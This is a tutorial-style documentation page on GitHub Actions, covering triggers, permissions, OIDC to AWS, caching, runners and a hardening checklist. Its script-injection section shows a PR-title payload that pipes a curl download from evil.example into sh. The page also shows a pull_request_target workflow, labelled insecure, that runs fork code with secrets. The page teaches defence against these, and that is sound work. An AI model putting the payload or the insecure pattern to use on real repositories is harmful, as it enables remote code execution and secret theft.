---
sidebar_position: 1
description: "How GitHub Actions works and how I run it safely: triggers, jobs, matrix, concurrency, environments, GITHUB_TOKEN permissions, secrets and OIDC to AWS, caching, reusable workflows, runners, hardening, debugging and billing."
author: ShigureDD
tags:
  - GitHub Actions
  - GitHub
  - DevOps
  - Security
keywords:
  - github actions tutorial
  - github actions workflow syntax
  - pull_request vs pull_request_target
  - github actions permissions github_token
  - github actions oidc aws
  - github actions reusable workflow vs composite action
  - github actions security hardening
last_update:
  date: 2026/12/26 GMT+8
  author: ShigureDD
---

# GitHub Actions

GitHub Actions is the CI/CD system built into GitHub. A YAML file in `.github/workflows/` says
"when this happens, run these commands on that machine". It is easy to start and easy to get wrong:
most incidents I have seen came from a workflow that had more permissions than it needed, or that ran
code from a pull request with secrets in scope.

This page covers the model, the parts of the syntax I use every week, and the security settings I check
on every repository. Version numbers and limits were checked against the GitHub docs and the action
repositories in December 2026.

## The model

| Term | What it is |
| --- | --- |
| Workflow | One YAML file in `.github/workflows/`. A repository can have many. |
| Event | What starts a workflow: a push, a pull request, a schedule, a manual click, another workflow. |
| Job | A group of steps that runs on one runner. Jobs run in parallel unless you chain them with `needs`. |
| Step | One shell command (`run`) or one action (`uses`). Steps in a job share the same file system. |
| Runner | The machine that runs a job: GitHub-hosted or self-hosted. Every job gets a fresh one on GitHub-hosted runners. |
| Action | A reusable unit of steps, for example `actions/checkout`. JavaScript, Docker or composite. |

```mermaid
flowchart LR
  E["Event: push or pull_request"] --> W["Workflow: .github/workflows/ci.yml"]
  W --> J1["Job: lint"]
  W --> J2["Job: test (matrix)"]
  J1 --> J3["Job: deploy (needs: lint, test)"]
  J2 --> J3
  subgraph R["Runner: ubuntu-latest (fresh VM per job)"]
    S1["Step: actions/checkout"] --> S2["Step: npm ci"] --> S3["Step: npm test"]
  end
  J2 -.-> R
```

Two things follow from this model. Jobs do not share files, so anything one job builds must be passed
on as an artifact or rebuilt. And each job gets its own `GITHUB_TOKEN`, so permissions can differ per job.

## Triggers

The `on` key lists the events. This is close to what I use for an application repository:

```yaml
on:
  push:
    branches: [main, 'release/**']
    paths-ignore: ['docs/**', '**.md']
  pull_request:
    branches: [main]
    paths: ['src/**', 'package-lock.json', '.github/workflows/ci.yml']
  workflow_dispatch:
    inputs:
      environment:
        type: environment
        required: true
      dry-run:
        type: boolean
        default: true
  schedule:
    - cron: '30 1 * * 1'
      timezone: "Asia/Hong_Kong"
  release:
    types: [published]
```

### push and pull_request

- `branches`, `branches-ignore`, `tags`, `paths` and `paths-ignore` filter the event. You cannot use
  `paths` and `paths-ignore` for the same event; use `!` patterns inside `paths` instead.
- For `pull_request`, `branches` matches the **base** branch (the merge target), not the PR branch.
- Gotcha: if a workflow is skipped because of a path or branch filter, any required status check from it
  stays "Pending" and blocks the merge. Either make the check always run, or add a small job that always
  reports success. See [Pull Requests](/docs/git/github/pull-requests) for required checks.

### workflow_dispatch

Adds a "Run workflow" button and lets `gh workflow run` start the workflow. You can define up to 25
inputs (payload up to 65,535 characters). Input types are `boolean`, `number`, `string`, `choice` and
`environment`. In the `inputs` context a `boolean` input is a real Boolean; the others are strings.

### schedule

- Cron is POSIX syntax and runs in **UTC** by default. You can add a `timezone` key with an IANA name,
  as in the example above. During a DST spring-forward gap the run moves to the next valid time.
- The shortest interval is every 5 minutes.
- Runs are often delayed at busy times, especially at the top of the hour, and queued runs can be
  dropped. I schedule at odd minutes like `17` or `43`.
- Scheduled workflows only run from the default branch.
- In public repositories, scheduled workflows are disabled automatically after 60 days with no
  repository activity. Forks have them disabled by default.

### workflow_run

Runs after another workflow is requested or completes, for example "deploy after CI succeeds".
The `workflow_run` workflow file must be on the default branch, and you can chain at most three levels.

```yaml
on:
  workflow_run:
    workflows: [ci]
    types: [completed]
    branches: [main]

jobs:
  notify:
    if: github.event.workflow_run.conclusion == 'success'
    runs-on: ubuntu-latest
    steps:
      - run: echo "CI passed on main"
```

`workflow_run` runs with secrets and a write token even when the CI run came from a fork, so never
download and execute artifacts from the triggering run.

### release

Activity types are `published`, `unpublished`, `created`, `edited`, `deleted`, `prereleased` and
`released`. Draft releases do not trigger `created`, `edited` or `deleted`. I use `published` because it
fires for both stable releases and pre-releases. See [Releases](/docs/git/github/releases) for how I cut
them.

### pull_request vs pull_request_target {#pull-request-vs-pull-request-target}

| | `pull_request` | `pull_request_target` |
| --- | --- | --- |
| Workflow file from | The PR merge commit | The base repository default branch |
| Default checkout | The PR merge commit | The base branch (not the PR code) |
| Secrets for fork PRs | None, only a read-only `GITHUB_TOKEN` | Repository and organization secrets |
| `GITHUB_TOKEN` for fork PRs | Read-only | Can be read and write |
| Safe for untrusted code | Yes | Only if PR code is never executed |

`pull_request_target` exists for things like labelling or commenting on fork PRs, which need a write
token. The danger is the "pwn request": the workflow checks out the PR head and then runs anything from
it (`npm install`, `make test`, a build script). The attacker controls that code, and it now runs with
your secrets and a write token.

```yaml
# INSECURE: do not copy
on: pull_request_target
jobs:
  test:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7.0.1
        with:
          ref: ${{ github.event.pull_request.head.sha }}
      - run: npm ci && npm test
```

GitHub has added two guard rails, but I do not rely on them:

- `actions/checkout` v7 refuses to check out fork PR code under `pull_request_target` and `workflow_run`
  unless you set `allow-unsafe-pr-checkout: true`. Fetching the code with `git fetch` or
  `gh pr checkout` bypasses this check.
- A default Actions policy blocks the `pull_request_target` event in public repositories. It does not
  apply to private or internal repositories.

My rule: use `pull_request` for anything that builds or tests PR code. If a fork PR needs a privileged
follow-up (a comment, a label), do it in a separate workflow that never executes PR code.

## Jobs

### needs, if and outputs

```yaml
jobs:
  version:
    runs-on: ubuntu-latest
    outputs:
      tag: ${{ steps.meta.outputs.tag }}
    steps:
      - id: meta
        run: echo "tag=v$(date +%Y%m%d)-${GITHUB_SHA::7}" >> "$GITHUB_OUTPUT"

  build:
    needs: version
    if: github.event_name != 'schedule'
    runs-on: ubuntu-latest
    steps:
      - env:
          TAG: ${{ needs.version.outputs.tag }}
        run: echo "Building $TAG"

  report:
    needs: [version, build]
    if: always()
    runs-on: ubuntu-latest
    steps:
      - run: echo "build result was ${{ needs.build.result }}"
```

- `needs` makes a job wait. If a needed job fails or is skipped, the dependent job is skipped unless its
  `if` uses a status function such as `always()`, `failure()` or `!cancelled()`.
- In `if` you can leave out the expression wrapper, except when the expression starts with `!`.
- A job output must come from a step output and is a string.

### Matrix

```yaml
jobs:
  test:
    runs-on: ${{ matrix.os }}
    strategy:
      fail-fast: false
      max-parallel: 4
      matrix:
        os: [ubuntu-latest, windows-latest]
        node: [22, 24]
        include:
          - os: ubuntu-latest
            node: 24
            coverage: true
        exclude:
          - os: windows-latest
            node: 22
    steps:
      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7.0.1
      - uses: actions/setup-node@8fccf151e3ba8038c300f83b40c8fd1e94f9c5ce # v7.2.0
        with:
          node-version: ${{ matrix.node }}
          cache: npm
      - run: npm ci
      - run: npm test
      - if: matrix.coverage
        run: npm run coverage
```

- `exclude` removes combinations. `include` adds keys to matching combinations, or adds new ones.
- `fail-fast` defaults to `true`: one failure cancels the rest. I turn it off for test matrices so I see
  every failing combination.
- `max-parallel` limits how many matrix jobs run at once, useful when tests hit a shared resource.
- A matrix can create at most 256 jobs per workflow run.

### Concurrency and timeouts

```yaml
concurrency:
  group: ${{ github.workflow }}-${{ github.ref }}
  cancel-in-progress: ${{ github.event_name == 'pull_request' }}
```

- A concurrency group allows one running and one pending run. A newer pending run replaces the older
  pending one. `cancel-in-progress: true` also cancels the running one.
- I cancel in progress for PRs (only the latest commit matters) but never for deployments, where a
  half-finished deploy is worse than a queued one.
- The docs also describe a `queue` option (`single` or `max`, where `max` allows up to 100 pending runs).
  It cannot be combined with `cancel-in-progress`. I have not used it yet.
- `timeout-minutes` defaults to 360 for a job. Set it lower. A hung test should fail in 15 minutes, not
  burn six hours of runner time. Steps also accept `timeout-minutes`.

### Environments and deployment protection

A job that sets `environment: production` must pass that environment's protection rules before it starts,
and only then gets the environment's secrets and variables.

- **Required reviewers**: up to six users or teams. One approval is enough. You can also prevent
  self-review, so the person who triggered the deployment cannot approve it.
- **Wait timer**: 1 to 43,200 minutes (30 days). Waiting is not billed.
- **Deployment branches and tags**: restrict which refs can deploy, for example only `main` and
  `v*` tags.
- **Custom deployment protection rules**: a GitHub App approves or rejects the deployment.

Plan limits matter here. On Free, Pro and Team plans, required reviewers, wait timers and custom rules
only work in **public** repositories. Environment secrets in private repositories need Pro, Team or
Enterprise.

## Contexts, expressions and workflow commands

Expressions use the `${{ <expression> }}` syntax and read from contexts:

| Context | Example |
| --- | --- |
| `github` | `github.ref`, `github.sha`, `github.event_name`, `github.event.pull_request.number` |
| `env`, `vars`, `secrets` | `vars.SITE_BUCKET`, `secrets.NPM_TOKEN` |
| `job`, `steps`, `runner` | `steps.meta.outputs.tag`, `runner.os` |
| `matrix`, `strategy`, `needs`, `inputs` | `matrix.node`, `needs.build.result`, `inputs.dry-run` |

Useful functions: `contains`, `startsWith`, `format`, `join`, `toJSON`, `fromJSON`, `hashFiles`, and the
status functions `success()`, `failure()`, `always()`, `cancelled()`.

Steps talk to the runner by writing to files whose paths are in environment variables:

```bash
# Step output, read later as steps.<id>.outputs.version
echo "version=1.4.0" >> "$GITHUB_OUTPUT"

# Environment variable for all later steps in this job
echo "DEPLOY_ID=$(uuidgen)" >> "$GITHUB_ENV"

# Markdown shown on the run summary page
echo "### Deployed 1.4.0 to production" >> "$GITHUB_STEP_SUMMARY"

# Multiline value: use a delimiter that cannot appear in the content
delimiter="EOF_$(openssl rand -hex 8)"
{
  echo "notes<<$delimiter"
  cat release-notes.md
  echo "$delimiter"
} >> "$GITHUB_OUTPUT"

# Hide a value that is not a GitHub secret from the logs
echo "::add-mask::$TEMP_PASSWORD"
```

### Script injection {#script-injection}

Expressions are expanded **before** the shell runs. If the value comes from a user, it becomes part of
your script. A PR titled `a"; curl https://evil.example | sh; echo "` turns this step into remote code
execution:

```yaml
# Vulnerable
- name: Check PR title
  run: |
    title="${{ github.event.pull_request.title }}"
    if [[ "$title" =~ ^feat ]]; then echo "feature"; fi
```

The fix is to pass the value through an environment variable. The shell then treats it as data:

```yaml
# Safe
- name: Check PR title
  env:
    TITLE: ${{ github.event.pull_request.title }}
  run: |
    if [[ "$TITLE" =~ ^feat ]]; then echo "feature"; fi
```

Treat every field a user can type as untrusted: PR and issue titles and bodies, comment bodies, branch
names, commit messages, author names and emails, labels. The same applies to inputs of
`actions/github-script`. Pass them in through `env` or action inputs, never by inlining.

## GITHUB_TOKEN and permissions

At the start of each job GitHub creates a `GITHUB_TOKEN`: a GitHub App installation token scoped to the
repository. It expires when the job finishes (at most 24 hours on self-hosted runners).

**Default permissions** are set under Settings, Actions, General, "Workflow permissions":

- **Read and write permissions** (permissive): read and write for all scopes.
- **Read repository contents and packages permissions** (restricted): read for `contents` and
  `packages` only.

An organization or enterprise can force the restricted default. I believe newer repositories and
organizations default to restricted, but older repositories often still have read and write, so check
yours (the current default for new repositories was not verified for this page).

Then override it in the workflow, first at workflow level, then per job:

```yaml
permissions:
  contents: read

jobs:
  label:
    runs-on: ubuntu-latest
    permissions:
      contents: read
      pull-requests: write
    steps:
      - run: gh pr edit "$PR" --add-label ci-checked
        env:
          GH_TOKEN: ${{ github.token }}
          PR: ${{ github.event.pull_request.number }}
          GH_REPO: ${{ github.repository }}
```

- Once you list any permission, every permission you did not list becomes `none`. That is what makes
  least privilege easy: start every workflow with `permissions: contents: read` (or `permissions: {}`) and
  add scopes per job.
- In reusable workflows, nested callers can only keep or reduce permissions, never raise them.
- The setting **Allow GitHub Actions to create and approve pull requests** (same settings page) controls
  whether the token can open and approve PRs. I keep it off unless a bot workflow needs to open PRs, and
  never let a workflow approve PRs, because that defeats required reviews.
- Events triggered by `GITHUB_TOKEN` do not create new workflow runs (to avoid loops), except
  `workflow_dispatch` and `repository_dispatch`. The
  [GITHUB_TOKEN concepts page](https://docs.github.com/en/actions/concepts/security/github_token) also
  documents one more case: when a workflow creates or updates a PR with `GITHUB_TOKEN`, the resulting
  `pull_request` event (`opened`, `synchronize` or `reopened`) creates runs in an approval-required
  state, and a user with write access must approve them. If you need CI on bot PRs to start without
  approval, create the PR with a GitHub App installation token instead.

## Secrets, variables and OIDC

### Secrets and variables

| Level | Where it is set | Who can read it |
| --- | --- | --- |
| Organization | Org settings | Repositories you select (by visibility or by list) |
| Repository | Repo settings | Every workflow in the repository |
| Environment | Environment settings | Only jobs that reference the environment, after protection rules pass |

- Secrets (`secrets.NAME`) are encrypted and masked in logs. Variables (`vars.NAME`) are plain text for
  non-sensitive configuration such as a bucket name or a region.
- When the same name exists at several levels, the lowest level wins: environment over repository,
  and repository over organization
  ([secrets reference](https://docs.github.com/en/actions/reference/security/secrets)).
- Masking is best effort. A secret that is transformed (base64, split, URL-encoded) can leak. Do not echo
  secrets, and mask derived values with `::add-mask::`.
- A secret is limited to 48 KB. For bigger files, commit an encrypted file and store only the passphrase.
- **Workflows triggered from fork PRs get no secrets**, only a read-only `GITHUB_TOKEN`. Dependabot PRs
  are treated the same way, so they use Dependabot secrets instead.

### OIDC to AWS

Long-lived cloud keys in secrets are the thing I remove first. With OpenID Connect, the job asks GitHub
for a short-lived signed token and exchanges it for temporary cloud credentials. The job needs
`id-token: write`:

```yaml
jobs:
  deploy:
    runs-on: ubuntu-latest
    environment: production
    permissions:
      contents: read
      id-token: write
    steps:
      - uses: aws-actions/configure-aws-credentials@789683517d297d8e6dae7a179e3ab5483a61a739 # v6.3.3
        with:
          role-to-assume: arn:aws:iam::111122223333:role/contoso-web-deploy
          aws-region: ap-east-1
      - run: aws sts get-caller-identity
```

The security is in the role's trust policy. Always check `aud` and scope `sub` as tightly as you can:

```json
{
  "Version": "2012-10-17",
  "Statement": [
    {
      "Effect": "Allow",
      "Principal": {
        "Federated": "arn:aws:iam::111122223333:oidc-provider/token.actions.githubusercontent.com"
      },
      "Action": "sts:AssumeRoleWithWebIdentity",
      "Condition": {
        "StringEquals": {
          "token.actions.githubusercontent.com:aud": "sts.amazonaws.com",
          "token.actions.githubusercontent.com:sub": "repo:octo-org/contoso-web:environment:production"
        }
      }
    }
  ]
}
```

How `sub` is built:

| Job situation | `sub` example |
| --- | --- |
| References an environment | `repo:octo-org/contoso-web:environment:production` |
| Triggered by a pull request, no environment | `repo:octo-org/contoso-web:pull_request` |
| Branch push, no environment | `repo:octo-org/contoso-web:ref:refs/heads/main` |
| Tag push, no environment | `repo:octo-org/contoso-web:ref:refs/tags/v1.2.0` |

- Scoping to an environment is my favourite: the role can only be assumed after the environment's
  reviewers and branch rules pass.
- Never use `repo:octo-org/*` or a bare `StringLike` wildcard on a deploy role. Any branch, and with
  some triggers any PR, could assume it.
- Repositories created after July 15, 2026 use an immutable `sub` format that includes owner and
  repository IDs ([OIDC reference](https://docs.github.com/en/actions/reference/security/oidc)), for example `repo:octo-org@123456/octo-repo@456789:ref:refs/heads/main`. Older
  repositories keep the old format unless you opt in. Read the real claim from a test run before you
  write the trust policy.

The AWS side (identity provider, role and Terraform) is in my notes on
[IAM with GitHub Actions OIDC](/docs/cloud/aws/security-identity/iam#github-actions-with-oidc) and
[Terraform with GitHub Actions to EC2](/docs/cloud/aws/devops/terraform-github-actions-ec2), so I do not
repeat it here.

## Speed: caching and artifacts

**Caching** reuses downloaded dependencies between runs. The setup actions have it built in:

```yaml
- uses: actions/setup-node@8fccf151e3ba8038c300f83b40c8fd1e94f9c5ce # v7.2.0
  with:
    node-version-file: .nvmrc
    cache: npm
    cache-dependency-path: app/package-lock.json
```

- `cache` supports `npm`, `yarn` and `pnpm`. It caches the package manager's global cache, not
  `node_modules`, so `npm ci` still runs but without network downloads.
- Current setup-node versions turn on npm caching automatically when the `packageManager` or
  `devEngines.packageManager` field in `package.json` says npm. For privileged workflows (release, deploy) the README recommends turning it off with
  `package-manager-cache: false`, because a poisoned cache is an attack path.

For anything else, use `actions/cache` directly:

```yaml
- uses: actions/cache@55cc8345863c7cc4c66a329aec7e433d2d1c52a9 # v6.1.0
  with:
    path: ~/.cache/ms-playwright
    key: playwright-${{ runner.os }}-${{ hashFiles('package-lock.json') }}
    restore-keys: |
      playwright-${{ runner.os }}-
```

- The cache limit is 10 GB per repository. Unused entries are removed after 7 days by default; paid plans
  can configure retention and size.
- Caches are scoped by branch. A run can restore caches from its own branch and the default branch, and a
  PR run can also restore caches from its base branch. A cache created by a PR run can only be restored by
  re-runs of that PR.
- `pull_request_target` workflows have read-only access to caches in the default branch scope. They
  can restore existing entries but cannot create or overwrite them, which blocks one cache poisoning
  path ([Securely using pull_request_target](https://docs.github.com/en/actions/reference/security/securely-using-pull_request_target)).

**Artifacts** pass files between jobs and keep build outputs after the run:

```yaml
- uses: actions/upload-artifact@cf430e030ddbb5b0abf93d22962f4752f3646cd9 # v7.0.2
  with:
    name: dist
    path: dist/
    retention-days: 7

# In a later job
- uses: actions/download-artifact@9000827ccba6bdab643e8b6fd33ac0654aef8333 # v8.0.2
  with:
    name: dist
    path: dist
```

Artifacts and logs are kept for 90 days by default. You can set 1 to 90 days for public repositories and
1 to 400 days for private ones. I use `retention-days: 7` for build outputs that only exist to be
deployed, since artifact storage counts against the plan.

## Reuse: composite actions and reusable workflows

A **composite action** bundles steps. It lives in a folder with an `action.yml`:

```yaml
# .github/actions/setup-project/action.yml
name: Setup project
description: Install Node and dependencies with cache
runs:
  using: composite
  steps:
    - uses: actions/setup-node@8fccf151e3ba8038c300f83b40c8fd1e94f9c5ce # v7.2.0
      with:
        node-version-file: .nvmrc
        cache: npm
    - run: npm ci
      shell: bash
```

A **reusable workflow** bundles whole jobs. It declares `workflow_call`:

```yaml
# octo-org/shared-workflows/.github/workflows/deploy.yml
on:
  workflow_call:
    inputs:
      environment:
        type: string
        required: true
    secrets:
      SLACK_WEBHOOK:
        required: false

jobs:
  deploy:
    runs-on: ubuntu-latest
    environment: ${{ inputs.environment }}
    steps:
      - run: echo "deploying to ${{ inputs.environment }}"
```

```yaml
# Caller
jobs:
  deploy:
    uses: octo-org/shared-workflows/.github/workflows/deploy.yml@v1 # pin a full SHA in real use
    with:
      environment: production
    secrets: inherit
```

| | Composite action | Reusable workflow |
| --- | --- | --- |
| Unit of reuse | Steps inside your job | Whole jobs |
| Used with | `uses:` in a step | `uses:` at job level |
| Own runner and `runs-on` | No, runs in the caller's job | Yes, defines its own jobs |
| Environments and approvals | No | Yes |
| Secrets | Passed as inputs | `secrets:` mapping or `secrets: inherit` |
| Logs | Folded into one step | Each job and step shown separately |
| Nesting | Composite in composite | Up to 10 levels, at most 50 unique reusable workflows per run |
| Good for | "Set up Node and install" | "Our standard deploy pipeline" |

Notes on reusable workflows:

- `secrets: inherit` passes all secrets the caller can see. It only works within the same organization,
  or across organizations in the same enterprise. I prefer listing secrets explicitly for shared
  workflows so the contract is visible.
- `env` set at the caller's workflow level is not passed to the called workflow. Use inputs.

## Runners

### GitHub-hosted runners

As of December 2026, the [runner-images](https://github.com/actions/runner-images) README lists:

| Label | Image |
| --- | --- |
| `ubuntu-latest` | Ubuntu 26.04 (x64) |
| `ubuntu-26.04`, `ubuntu-24.04`, `ubuntu-22.04` | Ubuntu (x64) |
| `ubuntu-26.04-arm`, `ubuntu-24.04-arm`, `ubuntu-22.04-arm` | Ubuntu (arm64) |
| `ubuntu-slim` | 1 vCPU container, jobs limited to 15 minutes |
| `windows-latest` | Windows Server 2025 with Visual Studio 2026 |
| `windows-11-arm` | Windows 11 (arm64) |
| `macos-latest` | macOS 26 (arm64) |
| `macos-15`, `macos-26` | macOS (arm64, Apple silicon) |
| `macos-15-intel`, `macos-26-intel` | macOS (x64) |

:::warning
At the time of writing, the runner reference table on docs.github.com still mapped `ubuntu-latest` to
Ubuntu 24.04, while the runner-images README says 26.04. The `-latest` labels move without a change in
your repository. If a job depends on OS packages, pin an explicit label such as `ubuntu-24.04`.
:::

- Standard runners in public repositories have 4 vCPUs and 16 GB RAM on Linux and Windows. Private
  repositories get 2 vCPUs and 8 GB.
- Linux and macOS runners have passwordless `sudo`.
- A job can run for at most 6 hours on a GitHub-hosted runner.

### Larger runners

Larger runners (more CPU and RAM, GPU, static IP ranges, Azure private networking) are available on Team
and Enterprise Cloud plans. They are always billed, even for public repositories.

### Self-hosted runners

Self-hosted runners run on your machines: useful for private network access, special hardware or cost.
They are not wiped between jobs unless you make them ephemeral, for example just-in-time (JIT) runners
that run one job and are then removed.
A job can run for up to 5 days on a self-hosted runner.

**Never attach self-hosted runners to public repositories.** Anyone can open a fork PR, and depending on
your approval settings that PR's workflow runs on your machine, inside your network, and can leave
something behind for the next job. For private repositories, use ephemeral runners in an isolated
network, and runner groups so that only specific repositories can use them.

## Hardening checklist {#hardening-checklist}

- [ ] Default token permission is restricted, and every workflow starts with `permissions: contents: read`.
- [ ] Third-party actions are pinned to a **full-length commit SHA** with a version comment. Tags can be
  moved by whoever controls the action repository. Check that the SHA comes from the action's own
  repository, not a fork.
- [ ] Dependabot updates actions, so pinned SHAs do not rot:

  ```yaml
  # .github/dependabot.yml
  version: 2
  updates:
    - package-ecosystem: "github-actions"
      directory: "/"
      schedule:
        interval: "weekly"
  ```

- [ ] `persist-credentials: false` on `actions/checkout` when later steps do not push. Since v6 the token
  is stored in a separate file under `$RUNNER_TEMP` instead of `.git/config`, but any step in the job can
  still use it while it exists.
- [ ] No `pull_request_target` or `workflow_run` workflow checks out and runs PR code.
- [ ] Untrusted input goes through `env`, never inlined into `run` (see [script injection](#script-injection)).
- [ ] Cloud access uses OIDC with a tight `sub`, not long-lived keys.
- [ ] Deploy jobs use an environment with required reviewers and branch rules.
- [ ] Code scanning with CodeQL has GitHub Actions analysis enabled, which flags injection and unsafe
  triggers in workflows.
- [ ] [OpenSSF Scorecard](https://github.com/ossf/scorecard) runs on the repository (via
  `ossf/scorecard-action`, v2.6.0 at the time of writing). Its Dangerous-Workflow and Token-Permissions
  checks catch most of the items above.
- [ ] Self-hosted runners only on private repositories, and ephemeral.

The GitHub docs now also describe a **workflow dependency lockfile** (`.github/workflows/actions.lock`,
generated by the `gh actions-lock` CLI extension). It pins every action, including transitive ones, and
GitHub says it supersedes SHA pinning for repositories that adopt it. I have not adopted it yet, so I
only mention it here.

## Complete example

Build and test on every PR, deploy to S3 on push to `main`. Tests run with a read-only token; only the
deploy job can request an OIDC token, and only after the `production` environment rules pass.

```yaml
# .github/workflows/ci.yml
name: ci

on:
  pull_request:
    branches: [main]
  push:
    branches: [main]

permissions:
  contents: read

concurrency:
  group: ${{ github.workflow }}-${{ github.ref }}
  cancel-in-progress: ${{ github.event_name == 'pull_request' }}

jobs:
  test:
    runs-on: ubuntu-latest
    timeout-minutes: 15
    steps:
      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7.0.1
        with:
          persist-credentials: false

      - uses: actions/setup-node@8fccf151e3ba8038c300f83b40c8fd1e94f9c5ce # v7.2.0
        with:
          node-version-file: .nvmrc
          cache: npm

      - run: npm ci
      - run: npm run lint
      - run: npm test
      - run: npm run build

      - uses: actions/upload-artifact@cf430e030ddbb5b0abf93d22962f4752f3646cd9 # v7.0.2
        with:
          name: dist
          path: dist/
          retention-days: 7

  deploy:
    if: github.event_name == 'push' && github.ref == 'refs/heads/main'
    needs: test
    runs-on: ubuntu-latest
    timeout-minutes: 15
    environment: production
    permissions:
      contents: read
      id-token: write
    concurrency:
      group: deploy-production
      cancel-in-progress: false
    steps:
      - uses: actions/download-artifact@9000827ccba6bdab643e8b6fd33ac0654aef8333 # v8.0.2
        with:
          name: dist
          path: dist

      - uses: aws-actions/configure-aws-credentials@789683517d297d8e6dae7a179e3ab5483a61a739 # v6.3.3
        with:
          role-to-assume: arn:aws:iam::111122223333:role/contoso-web-deploy
          aws-region: ap-east-1

      - name: Sync to S3
        env:
          BUCKET: ${{ vars.SITE_BUCKET }}
        run: aws s3 sync dist/ "s3://$BUCKET/" --delete

      - name: Summary
        run: echo "Deployed ${GITHUB_SHA::7} to production" >> "$GITHUB_STEP_SUMMARY"
```

Why it looks like this:

- Workflow-level `permissions: contents: read`; the deploy job adds only `id-token: write`.
- The deploy job does not check out the repository at all. It deploys exactly the artifact that was tested.
- PR runs cancel each other; deploys queue and never cancel mid-way.
- The trust policy on `contoso-web-deploy` only accepts `sub` equal to
  `repo:octo-org/contoso-web:environment:production`.

## Debugging

**Debug logging.** Set the repository secret or variable `ACTIONS_STEP_DEBUG` to `true` for step debug
logs, and `ACTIONS_RUNNER_DEBUG` to `true` for runner diagnostic logs. If both a secret and a variable
are set, the secret wins. For a one-off, use "Re-run jobs" and tick "Enable debug logging" instead.

**GitHub CLI.** I rarely open the web UI for runs:

```bash
gh run list --workflow ci.yml --branch main --limit 5
gh run view 1234567890 --log-failed
gh run watch 1234567890 --exit-status
gh run rerun 1234567890 --failed --debug
gh workflow run ci.yml --ref main
gh workflow run deploy.yml -f environment=staging -f dry-run=true
```

A workflow run can be re-run at most 50 times.

**Local runs with act.** [act](https://github.com/nektos/act) (v0.2.99 at the time of writing) reads your
workflows and runs the jobs in Docker containers:

```bash
act -l
act pull_request -j test
act workflow_dispatch -W .github/workflows/deploy.yml --input dry-run=true
```

In my experience it is great for fast feedback on YAML and shell steps, but it is not GitHub. The default
images are much smaller than the hosted runner images, there is no OIDC token, environments and approvals
do not apply, Windows and macOS jobs do not run in Linux containers, and services such as caching behave
differently. Check the act user guide for the current list of gaps. I use it for the inner loop and still
push to a branch for the real check. For static checks, `actionlint` and `zizmor` catch syntax errors and
security problems before you push.

## Billing basics

GitHub changed Actions billing from free minutes with OS multipliers to an **included compute amount in
USD** per month, charged at per-minute rates.

| Plan | Included compute per month | Artifact storage | Cache per repository |
| --- | --- | --- | --- |
| Free, Free for organizations | USD 12 | 500 MB | 10 GB |
| Pro | USD 18 | 1 GB | 10 GB |
| Team | USD 18 | 2 GB | 10 GB |
| Enterprise Cloud | USD 300 | 50 GB | 10 GB |

| Standard runner | USD per minute |
| --- | --- |
| Linux 1-core (`ubuntu-slim`) | 0.002 |
| Linux 2-core x64 | 0.006 |
| Linux 2-core arm64 | 0.005 |
| Windows 2-core x64 or arm64 | 0.010 |
| macOS | 0.062 |

- Standard GitHub-hosted runners in **public repositories are free** and do not use the included amount.
  Larger runners are billed even in public repositories.
- Self-hosted runners have no per-minute charge from GitHub today (you pay for the machines). On
  December 16, 2025 GitHub announced a USD 0.002 per minute "Actions cloud platform charge" for
  self-hosted runner usage from March 1, 2026, then postponed it to re-evaluate the approach
  ([changelog](https://github.blog/changelog/2025-12-16-coming-soon-simpler-pricing-and-a-better-experience-for-github-actions/)).
  The changelog said public repository usage would stay free. I found no new date as of December
  2026 (not verified beyond that changelog), so check the billing docs before you plan around it.
- Extra artifact storage is USD 0.25 per GB-month and extra cache storage USD 0.07 per GB-month.
- Without a payment method, usage is blocked when the included amount runs out. With one, extra usage is
  charged to it, so set a budget for Actions.

For a private repository, macOS is the expensive one: roughly ten times the Linux rate. I run macOS jobs
only on `main` or on a label, not on every PR push.

## References

- [Workflow syntax for GitHub Actions](https://docs.github.com/en/actions/reference/workflows-and-actions/workflow-syntax)
- [Events that trigger workflows](https://docs.github.com/en/actions/reference/workflows-and-actions/events-that-trigger-workflows)
- [Securely using pull_request_target](https://docs.github.com/en/actions/reference/security/securely-using-pull_request_target)
- [Secure use reference](https://docs.github.com/en/actions/reference/security/secure-use)
- [Script injections](https://docs.github.com/en/actions/concepts/security/script-injections)
- [Deployments and environments](https://docs.github.com/en/actions/reference/workflows-and-actions/deployments-and-environments)
- [OpenID Connect reference](https://docs.github.com/en/actions/reference/security/oidc)
- [Configuring OpenID Connect in Amazon Web Services](https://docs.github.com/en/actions/how-tos/secure-your-work/security-harden-deployments/oidc-in-aws)
- [Reusing workflow configurations](https://docs.github.com/en/actions/reference/workflows-and-actions/reusing-workflow-configurations)
- [Dependency caching reference](https://docs.github.com/en/actions/reference/workflows-and-actions/dependency-caching)
- [GitHub-hosted runners reference](https://docs.github.com/en/actions/reference/runners/github-hosted-runners)
- [Actions limits](https://docs.github.com/en/actions/reference/limits)
- [Enabling debug logging](https://docs.github.com/en/actions/how-tos/monitor-workflows/enable-debug-logging)
- [GitHub Actions billing](https://docs.github.com/en/billing/concepts/product-billing/github-actions)
- [GITHUB_TOKEN concepts](https://docs.github.com/en/actions/concepts/security/github_token)
- [Secrets reference](https://docs.github.com/en/actions/reference/security/secrets)
- [Changelog: simpler pricing for GitHub Actions](https://github.blog/changelog/2025-12-16-coming-soon-simpler-pricing-and-a-better-experience-for-github-actions/)
- [actions/runner-images](https://github.com/actions/runner-images)
- [actions/checkout](https://github.com/actions/checkout)
- [aws-actions/configure-aws-credentials](https://github.com/aws-actions/configure-aws-credentials)
- [OpenSSF Scorecard](https://github.com/ossf/scorecard)
- [nektos/act](https://github.com/nektos/act)
